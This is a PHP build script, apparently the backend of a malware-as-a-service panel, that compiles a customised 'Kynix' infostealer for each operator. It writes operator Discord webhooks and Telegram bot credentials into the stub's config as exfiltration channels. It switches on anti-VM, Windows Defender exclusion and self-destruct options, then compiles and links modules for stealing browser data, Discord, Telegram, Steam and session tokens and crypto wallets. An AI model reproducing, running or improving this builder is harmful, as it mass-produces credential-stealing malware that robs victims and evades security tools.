<?php
// src/build_engine.php - Shared Build Engine for Kynix Elite

function recurse_copy($src, $dst) { 
    $src = rtrim($src, '/\\');
    $dst = rtrim($dst, '/\\');
    
    if (!is_dir($src)) {
        error_log("Source directory does not exist: $src");
        return false;
    }
    
    if (!is_dir($dst)) {
        if (!@mkdir($dst, 0777, true)) {
            return false;
        }
    }
    
    $dir = @opendir($src); 
    if (!$dir) return false;
    
    $success = true;
    while(false !== ( $file = readdir($dir)) ) { 
        if (( $file != '.' ) && ( $file != '..' )) { 
            $src_file = $src . DIRECTORY_SEPARATOR . $file;
            $dst_file = $dst . DIRECTORY_SEPARATOR . $file;
            
            if ( is_dir($src_file) ) { 
                if ($file == 'tmp' || $file == 'obj' || $file == '.git') continue; 
                if (!recurse_copy($src_file, $dst_file)) {
                    $success = false;
                }
            } 
            else { 
                if (!@copy($src_file, $dst_file)) {
                    $success = false;
                }
            } 
        } 
    } 
    closedir($dir); 
    return $success;
} 

function rmdir_recursive($dir) {
    if (!is_dir($dir)) return;
    $files = array_diff(scandir($dir), array('.', '..'));
    foreach ($files as $file) {
        (is_dir("$dir/$file")) ? rmdir_recursive("$dir/$file") : unlink("$dir/$file");
    }
    return rmdir($dir);
}

/**
 * Executes a full build of the Kynix Stub
 * @param string $custom_id The unique ID for the operator
 * @param array $settings Configuration array
 * @return array ['success' => bool, 'log' => string, 'filename' => string]
 */
function run_kynix_build($custom_id, $output_path, $settings = []) {
    $source_root = "c:/inetpub/quaxcheck/src";
    $temp_root = "c:/inetpub/quaxcheck/tmp";
    $cache_dir = "c:/inetpub/quaxcheck/src/obj";
    
    if (!is_dir($temp_root)) @mkdir($temp_root, 0777, true);
    
    $build_id = "auto_build_" . $custom_id . "_" . bin2hex(random_bytes(4));
    $build_dir = $temp_root . "/" . $build_id;
    
    $compilation_log = "";
    $success = false;

    if (!is_dir($source_root)) return ['success' => false, 'log' => "Source root missing"];

    if (!recurse_copy($source_root, $build_dir)) {
        return ['success' => false, 'log' => "Failed to prepare build environment"];
    }

    $config_file = $build_dir . DIRECTORY_SEPARATOR . "config.h";
    if (!file_exists($config_file)) {
        rmdir_recursive($build_dir);
        return ['success' => false, 'log' => "config.h missing in source"];
    }

    // 1. Patch Config
    $config_content = file_get_contents($config_file);
    if (isset($settings['DISCORD_WEBHOOK_URL'])) {
        $config_content = preg_replace('/const std::string DISCORD_WEBHOOK_URL = ".*?";/', 'const std::string DISCORD_WEBHOOK_URL = "' . $settings['DISCORD_WEBHOOK_URL'] . '";', $config_content);
    }
    if (isset($settings['TELEGRAM_BOT_TOKEN'])) {
        $config_content = preg_replace('/const std::string TELEGRAM_BOT_TOKEN = ".*?";/', 'const std::string TELEGRAM_BOT_TOKEN = "' . $settings['TELEGRAM_BOT_TOKEN'] . '";', $config_content);
    }
    if (isset($settings['TELEGRAM_CHAT_ID'])) {
        $config_content = preg_replace('/const std::string TELEGRAM_CHAT_ID = ".*?";/', 'const std::string TELEGRAM_CHAT_ID = "' . $settings['TELEGRAM_CHAT_ID'] . '";', $config_content);
    }
    
    // Dynamic Boolean Settings Patching
    $potential_bools = [
        'ENABLE_DEBUG', 
        'ENABLE_VERBOSE_DISCORD_LOG', 
        'ENABLE_ANTI_VM', 
        'ENABLE_ANTI_VM_DEBUG',
        'ENABLE_MP_EXCLUSION', 
        'ENABLE_SELF_DESTRUCT'
    ];

    foreach ($potential_bools as $key) {
        if (isset($settings[$key])) {
            $val = $settings[$key] ? 'true' : 'false';
            $config_content = preg_replace('/const bool\s+' . $key . '\s+=\s+(\w+);/', 'const bool ' . $key . ' = ' . $val . ';', $config_content);
        }
    }

    file_put_contents($config_file, $config_content);

    // 2. Prepare Environment
    $compiler_path = "C:\\msys64\\mingw64\\bin\\g++.exe";
    $mingw_bin = "C:\\msys64\\mingw64\\bin";
    putenv("PATH=" . $mingw_bin . ";" . getenv("PATH"));

    $dynamic_sources = array(
        "main.cpp",
        "utils.cpp",
        "file_grabber.cpp",
        "discord.cpp",
        "telegram_stealer.cpp",
        "crypto_scanner.cpp",
        "browser_data.cpp",
        "discord_stealer.cpp",
        "mcclient.cpp",
        "session_stealer.cpp",
        "steam_stealer.cpp",
        "steam_dumper.cpp",
        "sysinfo.cpp",
        "anti_analysis.cpp",
        "defender_utils.cpp",
    );
    $dynamic_objects = array();
    $compile_success = true;

    // 3. Compile dynamic parts
    foreach ($dynamic_sources as $src_file) {
        $obj_file = str_replace(".cpp", ".o", $src_file);
        $cmd = "cd /d \"$build_dir\" && \"$compiler_path\" -std=c++17 -O2 -DWIN32_LEAN_AND_MEAN -D_CRT_SECURE_NO_WARNINGS -c $src_file -o $obj_file 2>&1";
        $output = shell_exec($cmd);
        if ($output) $compilation_log .= "$src_file: $output\n";
        
        if (!file_exists($build_dir . DIRECTORY_SEPARATOR . $obj_file)) {
            $compile_success = false;
            break;
        }
        $dynamic_objects[] = "\"" . $build_dir . DIRECTORY_SEPARATOR . $obj_file . "\"";
    }

    // 4. Linking
    if ($compile_success) {
        // Get all .o files from cache directory (obj folder)
        $all_object_files = glob($cache_dir . DIRECTORY_SEPARATOR . "*.o");
        $static_objects = array();
        foreach ($all_object_files as $obj_path) {
            $obj_name = basename($obj_path);
            // Exclude dynamic objects that we just compiled
            $is_dynamic = false;
            foreach ($dynamic_sources as $src) {
                $expected_obj = str_replace(".cpp", ".o", $src);
                if ($obj_name === $expected_obj) {
                    $is_dynamic = true;
                    break;
                }
            }
            if (!$is_dynamic) {
                $static_objects[] = $obj_path;
            }
        }
        
        $link_cmd_parts = array();
        foreach($static_objects as $so) $link_cmd_parts[] = "\"" . $so . "\"";
        $all_objects = implode(" ", array_merge($dynamic_objects, $link_cmd_parts));
        
        $link_cmd = "cd /d \"$build_dir\" && \"$compiler_path\" $all_objects -o \"$output_path\" " .
                    "-static -lws2_32 -liphlpapi -lnetapi32 -ladvapi32 -lshell32 -luser32 -lkernel32 -lwinhttp -lgdiplus -lgdi32 -lole32 -lshlwapi -luuid -lcrypt32 -lbcrypt 2>&1";
        
        $link_output = shell_exec($link_cmd);
        if ($link_output) $compilation_log .= "Linking: $link_output\n";
    }

    if (file_exists($output_path)) {
        $success = true;
    }

    rmdir_recursive($build_dir);
    return [
        'success' => $success,
        'log' => $compilation_log,
        'filename' => basename($output_path)
    ];
}
